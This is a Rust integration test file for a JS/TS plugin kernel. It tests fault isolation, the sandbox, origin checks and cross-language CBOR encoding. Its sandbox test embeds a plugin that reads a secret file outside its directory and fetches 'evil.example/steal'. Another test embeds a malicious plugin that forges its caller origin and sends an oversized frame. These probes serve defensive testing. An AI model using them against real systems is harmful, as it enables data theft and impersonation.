//! 经真实内核的 `js`（JS/TS 进程外插件）<-> `native` 双向一致性、沙箱、故障注入与跨语言 CBOR 逐字节对齐集成测试。

mod common;

use std::fs;
use std::process::Command;
use std::time::Duration;

use bytes::Bytes;
use common::dynamic::{library_path, loader_js_library_path, workspace_root, App};
use common::{build_env, cases, start_env, Mode, Options, Runtime};
use zpf_conformance::manifests::{echo2_manifest, PUBLISHER};
use zpf_conformance::wait::eventually;
use zpf_conformance::DriverFactory;
use zpf_kernel::error::ErrorCode;
use zpf_kernel::instance::Codec;
use zpf_kernel::profile::AppProfile;
use zpf_kernel::router::{BindMode, InvokeOpts};
use zpf_kernel::state::PluginState;

const ECHO_PROVIDER_JS_MANIFEST: &str = include_str!("../plugins/js-echo-provider/zpf.toml");
const ECHO_PROVIDER_JS_ENTRY: &str = include_str!("../plugins/js-echo-provider/index.mjs");

macro_rules! js_cases {
    ($mod_name:ident, $opts:expr, $(($name:ident, $with_fn:ident)),+ $(,)?) => {
        mod $mod_name {
            use super::*;

            $(
                #[tokio::test(flavor = "multi_thread", worker_threads = 4)]
                async fn $name() {
                    cases::$with_fn(Mode::Dynamic, $opts).await;
                }
            )+
        }
    };
}

js_cases!(
    provider_js,
    Options::default().with_provider(Runtime::Js),
    (case_unary_roundtrip, case_unary_roundtrip_with),
    (
        case_stream_and_backpressure,
        case_stream_and_backpressure_with
    ),
    (case_cancel, case_cancel_with),
    (case_deadline_unary, case_deadline_unary_with),
    (case_deadline_stream, case_deadline_stream_with),
    (
        case_deadline_propagates_downstream,
        case_deadline_propagates_downstream_with
    ),
    (case_rebindable_rebinding, case_rebindable_rebinding_with),
    (case_acl_denied, case_acl_denied_with),
    (case_panic_isolation, case_panic_isolation_with),
    (case_lifecycle_order, case_lifecycle_order_with),
    (case_whoami_metadata, case_whoami_metadata_with),
    (
        case_i4_downstream_fault_is_unavailable,
        case_i4_downstream_fault_is_unavailable_with
    ),
    (case_shutdown, case_shutdown_with),
    (
        case_object_reply_invoke_and_release,
        case_object_reply_invoke_and_release_with
    ),
    (case_object_borrow, case_object_borrow_with),
    (case_object_own_transfer, case_object_own_transfer_with),
    (case_object_provider_gone, case_object_provider_gone_with),
);

js_cases!(
    consumer_js,
    Options::default().with_consumer(Runtime::Js),
    (case_unary_roundtrip, case_unary_roundtrip_with),
    (
        case_stream_and_backpressure,
        case_stream_and_backpressure_with
    ),
    (case_cancel, case_cancel_with),
    (case_deadline_unary, case_deadline_unary_with),
    (case_deadline_stream, case_deadline_stream_with),
    (
        case_deadline_propagates_downstream,
        case_deadline_propagates_downstream_with
    ),
    (case_rebindable_rebinding, case_rebindable_rebinding_with),
    (case_acl_denied, case_acl_denied_with),
    (case_panic_isolation, case_panic_isolation_with),
    (case_lifecycle_order, case_lifecycle_order_with),
    (case_whoami_metadata, case_whoami_metadata_with),
    (
        case_i4_downstream_fault_is_unavailable,
        case_i4_downstream_fault_is_unavailable_with
    ),
    (case_shutdown, case_shutdown_with),
    (
        case_object_reply_invoke_and_release,
        case_object_reply_invoke_and_release_with
    ),
    (case_object_borrow, case_object_borrow_with),
    (case_object_own_transfer, case_object_own_transfer_with),
    (case_object_provider_gone, case_object_provider_gone_with),
);

/// 动态 `dlopen` 装入 `zpf.loader.js` cdylib，并直接加载 `.ts` TypeScript 强类型插件运行。
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn dynamic_dlopen_loader_js_and_typescript_plugin() {
    let app = App::new();
    let loader_lib = loader_js_library_path();
    let consumer_lib = library_path("echo-consumer");

    app.install("loader-js", zpf_loader_js::PLUGIN.manifest, &loader_lib);
    app.install("consumer", echo_consumer::PLUGIN.manifest, &consumer_lib);

    let ts_manifest =
        ECHO_PROVIDER_JS_MANIFEST.replace("artifacts/index.mjs", "artifacts/index.ts");
    let ts_entry = format!(
        "// TypeScript 免预编译直跑验证\ninterface Tag {{ readonly label: string; }}\nconst _tag: Tag = {{ label: 'ts-ok' }};\nvoid _tag;\n{ECHO_PROVIDER_JS_ENTRY}"
    );
    let echo_root = app.install_manifest("echo", &ts_manifest);
    fs::create_dir_all(echo_root.join("artifacts")).unwrap();
    fs::write(echo_root.join("artifacts/index.ts"), ts_entry).unwrap();

    app.write_profile(&["zpf.loader.js", "test.echo", "test.consumer"], None);
    let builder = app
        .boot()
        .into_builder()
        .expect("动态 dlopen zpf.loader.js 失败");
    let env = start_env(Mode::Dynamic, builder, DriverFactory::new(), Some(app)).await;

    assert_eq!(
        env.call_text(env.relay, "ping", b"ts-direct").await,
        "test.echo:ts-direct"
    );
    env.wait_idle().await;
    env.finish().await;
}

/// 对正在执行 `sleep` 的 JS 提供者子进程发 `SIGKILL`，验证在途调用立即返回 `PluginFault`、能力撤回且邻居保持 `Active`。
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn sigkill_on_js_provider_isolates_fault_and_keeps_peers_active() {
    let env = build_env(Mode::Dynamic, Options::default().with_provider(Runtime::Js)).await;
    let echo_sticky = env.bind(
        "test.echo/echo@^1",
        Some("zpf.provider=test.echo"),
        BindMode::Sticky,
    );
    let host = env.host();
    let sleep_task = tokio::spawn(async move {
        host.invoke(
            echo_sticky,
            "sleep",
            Bytes::from_static(b"600000"),
            Codec::Raw,
            InvokeOpts::default(),
        )
        .await
    });

    for _ in 0..80 {
        if env.counter(env.echo, "started_count").await == 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(15)).await;
    }

    let echo_data_dir = env.app_path().join(".zpf/plugins/test.echo");
    let pid = zpf_loader_js::child_pid_for_data_dir(&echo_data_dir)
        .expect("应能按唯一数据目录查询到 JS 子进程 PID");
    unsafe {
        libc::kill(pid as i32, libc::SIGKILL);
    }

    let err = tokio::time::timeout(Duration::from_secs(5), sleep_task)
        .await
        .expect("SIGKILL 后在途调用未及时返回")
        .unwrap()
        .expect_err("被强杀 JS 子进程的在途调用应失败");
    assert_eq!(err.code, ErrorCode::PluginFault, "{err}");

    env.wait_state("test.echo", PluginState::Failed).await;
    assert_eq!(env.state("test.consumer"), PluginState::Active);
    assert!(env
        .call_text(env.relay, "self-check", b"")
        .await
        .starts_with("consumer:ok"));
    env.finish().await;
}

/// 对 JS 子进程发 `SIGSTOP` 冻结事件循环，验证 `$/ping` 心跳超时自动判定 `PluginFault` 并强杀回收。
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn sigstop_heartbeat_timeout_marks_js_plugin_failed() {
    let app = App::new();
    let consumer_lib = library_path("echo-consumer");
    app.install("consumer", echo_consumer::PLUGIN.manifest, &consumer_lib);

    let fast_ping_manifest = format!(
        "{ECHO_PROVIDER_JS_MANIFEST}\n[runtime.js]\nping_interval = \"80ms\"\nping_timeout = \"80ms\"\nping_max_misses = 2\n"
    );
    app.install_js("echo", &fast_ping_manifest, ECHO_PROVIDER_JS_ENTRY);
    app.write_profile(&["zpf.loader.js", "test.echo", "test.consumer"], None);

    let builder = app
        .boot()
        .static_plugin(&zpf_loader_js::PLUGIN)
        .into_builder()
        .unwrap();
    let env = start_env(Mode::Dynamic, builder, DriverFactory::new(), Some(app)).await;

    let echo_data_dir = env.app_path().join(".zpf/plugins/test.echo");
    let pid = zpf_loader_js::child_pid_for_data_dir(&echo_data_dir).unwrap();

    // 发送 SIGSTOP 使 JS 进程失去响应
    unsafe {
        libc::kill(pid as i32, libc::SIGSTOP);
    }

    // 触发一次调用让路由感知或等待心跳触发 fail_process 后下一次调用触发路由状态收敛
    let err = env.call(env.echo, "echo", b"probe").await.unwrap_err();
    assert_eq!(err.code, ErrorCode::PluginFault, "{err}");
    env.wait_state("test.echo", PluginState::Failed).await;
    assert_eq!(env.state("test.consumer"), PluginState::Active);
    env.finish().await;
}

/// `host_group` 共享单进程验证：同组 `test.echo` 与 `test.echo2` 共享同一 PID，且强杀该进程只影响同组插件。
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn host_group_shares_single_process_and_crash_isolates_group() {
    let app = App::new();
    let consumer_lib = library_path("echo-consumer");
    app.install("consumer", echo_consumer::PLUGIN.manifest, &consumer_lib);

    let grp_manifest_1 =
        format!("{ECHO_PROVIDER_JS_MANIFEST}\n[runtime.js]\nhost_group = \"shared-v8\"\n");
    let grp_manifest_2 = format!(
        "{}\n[runtime.js]\nhost_group = \"shared-v8\"\n",
        echo2_manifest(ECHO_PROVIDER_JS_MANIFEST)
    );
    app.install_js("echo", &grp_manifest_1, ECHO_PROVIDER_JS_ENTRY);
    app.install_js("echo2", &grp_manifest_2, ECHO_PROVIDER_JS_ENTRY);
    app.write_profile(
        &["zpf.loader.js", "test.echo", "test.echo2", "test.consumer"],
        None,
    );

    let builder = app
        .boot()
        .static_plugin(&zpf_loader_js::PLUGIN)
        .into_builder()
        .unwrap();
    let env = start_env(Mode::Dynamic, builder, DriverFactory::new(), Some(app)).await;

    let echo1 = env.bind(
        "test.echo/echo@^1",
        Some("zpf.provider=test.echo"),
        BindMode::Sticky,
    );
    let echo2 = env.bind(
        "test.echo/echo@^1",
        Some("zpf.provider=test.echo2"),
        BindMode::Sticky,
    );

    let pid1: u32 = env.call_text(echo1, "pid", b"").await.parse().unwrap();
    let pid2: u32 = env.call_text(echo2, "pid", b"").await.parse().unwrap();
    assert!(pid1 > 0);
    assert_eq!(pid1, pid2, "同 host_group 插件必须运行在同一 JS 子进程内");

    assert_eq!(env.call_text(echo1, "echo", b"1").await, "test.echo:1");
    assert_eq!(env.call_text(echo2, "echo", b"2").await, "test.echo2:2");

    // 强杀共享进程，同组两个插件连接均断开，消费者保持健康
    unsafe {
        libc::kill(pid1 as i32, libc::SIGKILL);
    }
    eventually("同组插件调用均因共享进程死亡失败", || async {
        env.call(echo1, "echo", b"x").await.is_err() && env.call(echo2, "echo", b"x").await.is_err()
    })
    .await;
    env.wait_state("test.echo", PluginState::Failed).await;
    env.wait_state("test.echo2", PluginState::Failed).await;
    assert_eq!(env.state("test.consumer"), PluginState::Active);
    env.finish().await;
}

/// 验证 Node `--permission` 文件系统沙箱与 `fetch` 网络白名单拦截，同时允许写入插件自己的 `$PLUGIN_DATA`。
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn node_permission_and_fetch_guard_block_unauthorized_fs_and_net() {
    let app = App::new();
    let secret_file = app.path().join("outside_secret.txt");
    fs::write(&secret_file, "top-secret").unwrap();

    let probe_manifest = format!(
        r#"schema = 1

[plugin]
name = "test.echo"
version = "1.0.0"
publisher = "{PUBLISHER}"

[runtime]
loader = "js"
entry = "artifacts/index.mjs"

[permissions]
net = ["allowed.example:443"]

[[provides]]
interface = "test.echo/echo@1.0.0"
"#
    );

    let probe_js = format!(
        r#"import fs from "node:fs";
import path from "node:path";
import {{ Codec, definePlugin, ZpfError }} from "@zpf/plugin-sdk";

const enc = (s) => new TextEncoder().encode(String(s));

export default definePlugin({{
  async init(ctx) {{
    await ctx.register("test.echo/echo@1.0.0", {{}});
    return {{
      async invoke(call) {{
        if (call.method === "echo") {{
          return {{ payload: enc("test.echo:ok"), codec: Codec.RAW }};
        }}
        if (call.method === "write-self-data") {{
          const p = path.join(process.cwd(), "ok.txt");
          fs.writeFileSync(p, "written");
          return {{ payload: enc(fs.readFileSync(p, "utf8")), codec: Codec.RAW }};
        }}
        if (call.method === "read-outside") {{
          try {{
            fs.readFileSync({secret_path:?}, "utf8");
            return {{ payload: enc("ALLOWED"), codec: Codec.RAW }};
          }} catch (e) {{
            return {{ payload: enc(`BLOCKED:${{e.code ?? e.message}}`), codec: Codec.RAW }};
          }}
        }}
        if (call.method === "fetch-unlisted") {{
          await fetch("https://evil.example:443/steal");
          return {{ payload: enc("ALLOWED"), codec: Codec.RAW }};
        }}
        throw ZpfError.invalidArgument("unknown");
      }},
    }};
  }},
}});
"#,
        secret_path = secret_file.to_string_lossy()
    );

    app.install_js("echo", &probe_manifest, &probe_js);
    let consumer_lib = library_path("echo-consumer");
    app.install("consumer", echo_consumer::PLUGIN.manifest, &consumer_lib);

    let profile_toml = format!(
        r#"schema = 1

[app]
name = "sandbox-check"

[publishers]
zero = {{ key = "{PUBLISHER}" }}

[sources]
catalogs = ["dir:./plugins"]

[plugins]
"zpf.loader.js" = {{ version = "^1" }}
"test.echo" = {{ version = "^1" }}
"test.consumer" = {{ version = "^1" }}

[grants."test.echo"]
net = ["allowed.example:443"]
"#
    );
    fs::write(app.profile_path(), profile_toml).unwrap();

    let builder = app
        .boot()
        .static_plugin(&zpf_loader_js::PLUGIN)
        .into_builder()
        .unwrap();
    let env = start_env(Mode::Dynamic, builder, DriverFactory::new(), Some(app)).await;

    assert_eq!(
        env.call_text(env.echo, "write-self-data", b"").await,
        "written"
    );
    let outside = env.call_text(env.echo, "read-outside", b"").await;
    assert!(
        outside.starts_with("BLOCKED:"),
        "未授权外部文件读取必须被 Node --permission 拦截，实际: {outside}"
    );
    let net_err = env.call(env.echo, "fetch-unlisted", b"").await.unwrap_err();
    assert_eq!(net_err.code, ErrorCode::PermissionDenied, "{net_err}");

    env.finish().await;
}

/// 验证 `[debug] inspect = true` 在生产环境与非回环地址下直接拒绝（03 章第 5.4 节 & ADR-010）。
#[test]
fn debug_inspect_rejected_in_production_and_non_loopback_host() {
    let prod_toml = format!(
        r#"schema = 1
[app]
name = "prod-app"
mode = "production"

[publishers]
zero = {{ key = "{PUBLISHER}" }}

[debug]
inspect = true
"#
    );
    let err = AppProfile::parse(&prod_toml, "zpf.app.toml").unwrap_err();
    assert!(
        err.message.contains("生产环境"),
        "生产环境开启 inspect 必须失败: {err}"
    );

    let wildcard_toml = format!(
        r#"schema = 1
[app]
name = "dev-app"

[publishers]
zero = {{ key = "{PUBLISHER}" }}

[debug."test.echo"]
inspect = true
host = "0.0.0.0"
"#
    );
    let err2 = AppProfile::parse(&wildcard_toml, "zpf.app.toml").unwrap_err();
    assert!(
        err2.message.contains("127.0.0.1"),
        "绑定 0.0.0.0 必须被拒绝: {err2}"
    );

    let valid_dev_toml = format!(
        r#"schema = 1
[app]
name = "dev-app"
mode = "development"

[publishers]
zero = {{ key = "{PUBLISHER}" }}

[debug."test.echo"]
inspect = true
host = "127.0.0.1"
"#
    );
    let parsed =
        AppProfile::parse(&valid_dev_toml, "zpf.app.toml").expect("开发环境 127.0.0.1 应通过");
    assert!(parsed.inspect_enabled_for("test.echo", PUBLISHER));
    assert!(!parsed.inspect_enabled_for("test.other", PUBLISHER));
}

/// 验证 JS 插件伪造出站 `origin` 被拒绝（`PermissionDenied`），且发送超过 `max_frame_size` 的超大帧立即触发故障隔离。
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn forged_origin_and_oversized_frame_rejected_for_js_plugin() {
    let app = App::new();
    let consumer_lib = library_path("echo-consumer");
    app.install("consumer", echo_consumer::PLUGIN.manifest, &consumer_lib);

    let malicious_manifest = format!(
        r#"schema = 1

[plugin]
name = "test.echo"
version = "1.0.0"
publisher = "{PUBLISHER}"

[runtime]
loader = "js"
entry = "artifacts/index.mjs"

[runtime.js]
max_frame_size = "64KiB"

[contracts]
"test.consumer" = "^1"

[[requires]]
interface = "test.consumer/relay@^1"
when = "lazy"
optional = true

[[provides]]
interface = "test.echo/echo@1.0.0"
"#
    );

    // 恶意插件：支持发起伪造 origin 的底层 ZPP host/invoke，以及直接向 stdout 写出声明为 1MiB 的超大帧头
    let malicious_js = r#"import process from "node:process";
import { Readable, Writable } from "node:stream";
import { Codec, ZppConnection, ZppMethod, ZpfError } from "@zpf/plugin-sdk";

const origStdout = process.stdout;
const conn = new ZppConnection(Readable.toWeb(process.stdin), Writable.toWeb(origStdout), {
  codec: process.env.ZPF_ZPP_CODEC === "json" ? "json" : "msgpack",
  isChild: true,
});

conn.requestHandler = async (method, params) => {
  if (method === ZppMethod.PLUGIN_INIT || method === ZppMethod.PLUGIN_START || method === ZppMethod.PLUGIN_STOP) {
    if (method === ZppMethod.PLUGIN_INIT) {
      await conn.request(ZppMethod.HOST_REGISTER, {
        interface: "test.echo/echo@1.0.0",
        attributes: [],
      });
    }
    return {};
  }
  if (method === ZppMethod.PLUGIN_INVOKE) {
    if (params.method === "echo") {
      return { payload: new TextEncoder().encode("test.echo:init"), codec: Codec.RAW, handles: [] };
    }
    if (params.method === "forge-origin") {
      const targetRes = await conn.request(ZppMethod.HOST_LOOKUP_ONE, {
        interface_req: "test.consumer/relay@^1",
        mode: 0,
      });
      await conn.request(ZppMethod.HOST_INVOKE, {
        target: BigInt(targetRes.handle),
        call_id: 999n,
        method: "self-check",
        payload: new Uint8Array(0),
        codec: Codec.RAW,
        handles: [],
        meta: {
          caller: "",
          origin: ["forged.attacker", "9.9.9", "ed25519:7q3kx2ab7q3kx2ab7q3kx2ab7q3kx2ab7q3kx2ab7q3kx2ab7q3k"],
          headers: [],
        },
      });
      return { payload: new TextEncoder().encode("UNEXPECTED"), codec: Codec.RAW, handles: [] };
    }
    if (params.method === "oversize-frame") {
      // 直接向管道写入 1MiB 帧长前缀（大于配置的 64KiB max_frame_size）
      const hdr = new Uint8Array([0x00, 0x10, 0x00, 0x01, 0x00]);
      origStdout.write(hdr);
      await new Promise((r) => setTimeout(r, 5000));
      return { payload: new Uint8Array(0), codec: Codec.RAW, handles: [] };
    }
  }
  throw ZpfError.invalidArgument("unsupported");
};

const hello = await conn.request(ZppMethod.ZPP_HELLO, {
  protocol_version: 1,
  sdk_version: "0.1.0",
  plugin_id: "test.echo",
});
conn.setNegotiatedParams({
  codec: hello.codec,
  maxFrameSize: Number(hello.max_frame_size),
  initialCredit: Number(hello.initial_credit),
});
await conn.closedPromise;
"#;

    app.install_js("echo", &malicious_manifest, malicious_js);
    app.write_profile(&["zpf.loader.js", "test.echo", "test.consumer"], None);

    let builder = app
        .boot()
        .static_plugin(&zpf_loader_js::PLUGIN)
        .into_builder()
        .unwrap();
    let env = start_env(Mode::Dynamic, builder, DriverFactory::new(), Some(app)).await;

    // 1. 伪造 origin 必须被 zpf-loader-js 拦截并返回 PermissionDenied，插件仍活着可继续测试超大帧
    let forge_err = env.call(env.echo, "forge-origin", b"").await.unwrap_err();
    assert_eq!(forge_err.code, ErrorCode::PermissionDenied, "{forge_err}");

    // 2. 发送超过 64KiB 上限的超大帧头立即触发协议断开与 PluginFault 故障隔离
    let frame_err = env.call(env.echo, "oversize-frame", b"").await.unwrap_err();
    assert_eq!(frame_err.code, ErrorCode::PluginFault, "{frame_err}");
    env.wait_state("test.echo", PluginState::Failed).await;

    env.finish().await;
}

/// 08 章第 10 节：同份 WIT 契约在 Rust `zpf-codec` 与 TypeScript `@zpf/plugin-sdk` + `zpf-bindgen --lang ts`
/// 下的确定性 CBOR 逐字节一致性 golden 测试（含最短浮点、可选字段、u64 BigInt 与 ADR-015 开放变体 `$unknown`）。
#[test]
fn cbor_cross_language_golden_byte_for_byte_consistency() {
    let wit_src = r#"package demo:golden@1.0.0;

interface wire {
  /// @open
  enum status {
    ready,
    busy,
  }

  /// @open
  variant event {
    ping,
    metric(f64),
  }

  flags perms {
    read,
    write,
  }

  record envelope {
    seq: u64,
    ratio: f64,
    note: option<string>,
    state: status,
    ev: event,
    access: perms,
  }

  send: func(env: envelope) -> envelope;
}
"#;

    let tmp = tempfile::tempdir().unwrap();
    let wit_path = tmp.path().join("golden.wit");
    fs::write(&wit_path, wit_src).unwrap();

    // 1. 生成 TypeScript 绑定文件
    let sdk_index = workspace_root().join("packages/plugin-sdk/src/index.mjs");
    let sdk_url = format!("file://{}", sdk_index.display());
    let ts_src = zpf_bindgen::generate_ts_with(&zpf_bindgen::TsOptions {
        base: zpf_bindgen::Options {
            contract: wit_path.clone(),
            package: None,
            side: zpf_bindgen::Side::Both,
        },
        sdk_import: sdk_url.clone(),
    })
    .expect("生成 TS 绑定失败");
    fs::write(tmp.path().join("bindings.ts"), &ts_src).unwrap();

    // 2. 用 Rust zpf-codec 动态路径编码两份代表性样本（已知分支 + @open 未知分支）
    let parsed_wit = zpf_contract::parse_str("golden.wit", wit_src).unwrap();
    let expanded = parsed_wit.expand_interface("demo:golden", "wire").unwrap();
    let env_ty = &expanded.functions[0].params[0].1;

    // 样本 A：1.5 走 f16 最短浮点，note = None（确定性省略/null 对齐），已知枚举与变体
    let fields_a = vec![
        ("seq".into(), zpf_codec::Value::Int(9_007_199_254_740_993)),
        ("ratio".into(), zpf_codec::Value::Float(1.5)),
        ("note".into(), zpf_codec::Value::Option(None)),
        ("state".into(), zpf_codec::Value::Enum("ready".into())),
        (
            "ev".into(),
            zpf_codec::Value::Variant {
                case: "metric".into(),
                payload: Some(Box::new(zpf_codec::Value::Float(3.25))),
            },
        ),
        (
            "access".into(),
            zpf_codec::Value::Flags(vec!["read".into(), "write".into()]),
        ),
    ];
    let rust_bytes_a = zpf_codec::encode(
        zpf_codec::Format::Cbor,
        env_ty,
        &zpf_codec::Value::Record(fields_a),
    )
    .unwrap();

    // 样本 B：开放枚举未知分支 `future-state` + 开放变体未知分支 `future-ev([1, true])`
    let raw_unknown_payload: zpf_codec::RawValue =
        zpf_codec::serde_support::from_slice(&[0x82, 0x01, 0xf5]).unwrap();
    let fields_b = vec![
        ("seq".into(), zpf_codec::Value::Int(42)),
        ("ratio".into(), zpf_codec::Value::Float(0.1)),
        (
            "note".into(),
            zpf_codec::Value::Option(Some(Box::new(zpf_codec::Value::String("你好".into())))),
        ),
        (
            "state".into(),
            zpf_codec::Value::Enum("future-state".into()),
        ),
        (
            "ev".into(),
            zpf_codec::Value::Variant {
                case: "future-ev".into(),
                payload: Some(Box::new(zpf_codec::Value::Raw(raw_unknown_payload))),
            },
        ),
        (
            "access".into(),
            zpf_codec::Value::Flags(vec!["write".into()]),
        ),
    ];
    let rust_bytes_b = zpf_codec::encode(
        zpf_codec::Format::Cbor,
        env_ty,
        &zpf_codec::Value::Record(fields_b),
    )
    .unwrap();

    let hex = |bytes: &[u8]| -> String { bytes.iter().map(|b| format!("{b:02x}")).collect() };
    let hex_a = hex(&rust_bytes_a);
    let hex_b = hex(&rust_bytes_b);

    // 3. 在 Node 22 中加载生成的 bindings.ts 与 @zpf/plugin-sdk，验证解码再重编码与直接编码逐字节 100% 一致
    let check_script = format!(
        r#"import assert from "node:assert/strict";
import {{ Codec, decodePayload, encodePayload }} from {sdk_url:?};
import * as gen from "./bindings.ts";

const toHex = (u8) => Buffer.from(u8).toString("hex");
const fromHex = (h) => new Uint8Array(Buffer.from(h, "hex"));

const envDesc = {{
  k: "record",
  fields: [
    {{ wit: "seq", js: "seq", ty: {{ k: "u64" }} }},
    {{ wit: "ratio", js: "ratio", ty: {{ k: "f64" }} }},
    {{ wit: "note", js: "note", optional: true, ty: {{ k: "option", inner: {{ k: "string" }} }} }},
    {{ wit: "state", js: "state", ty: {{ k: "enum", open: true, cases: ["ready", "busy"] }} }},
    {{
      wit: "ev",
      js: "ev",
      ty: {{
        k: "variant",
        open: true,
        cases: [
          {{ wit: "ping", js: "ping", ty: null }},
          {{ wit: "metric", js: "metric", ty: {{ k: "f64" }} }},
        ],
      }},
    }},
    {{ wit: "access", js: "access", ty: {{ k: "flags", open: false, flags: ["read", "write"] }} }},
  ],
}};

assert.equal(typeof gen.implementWire, "function");

const tsValA = {{
  seq: 9007199254740993n,
  ratio: 1.5,
  note: null,
  state: "ready",
  ev: {{ tag: "metric", val: 3.25 }},
  access: ["write", "read"],
}};
const tsHexA = toHex(encodePayload(envDesc, tsValA, Codec.CBOR, null));
assert.equal(tsHexA, {hex_a:?}, "样本 A 跨语言 CBOR 字节必须完全一致");

const decodedB = decodePayload(envDesc, fromHex({hex_b:?}), Codec.CBOR, null);
assert.deepEqual(decodedB.state, {{ $unknown: "future-state" }});
assert.equal(decodedB.ev.$unknown, "future-ev");
const reencodedHexB = toHex(encodePayload(envDesc, decodedB, Codec.CBOR, null));
assert.equal(reencodedHexB, {hex_b:?}, "样本 B 开放变体未知分支往返 CBOR 字节必须逐字节无损");
console.log("GOLDEN_OK");
"#,
    );
    let script_path = tmp.path().join("verify_golden.mts");
    fs::write(&script_path, check_script).unwrap();

    let out = Command::new("node")
        .arg("--no-warnings")
        .arg("--experimental-strip-types")
        .arg(&script_path)
        .current_dir(tmp.path())
        .output()
        .expect("运行 node golden 校验失败");
    assert!(
        out.status.success(),
        "跨语言 CBOR golden 校验失败:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(String::from_utf8_lossy(&out.stdout).contains("GOLDEN_OK"));
}
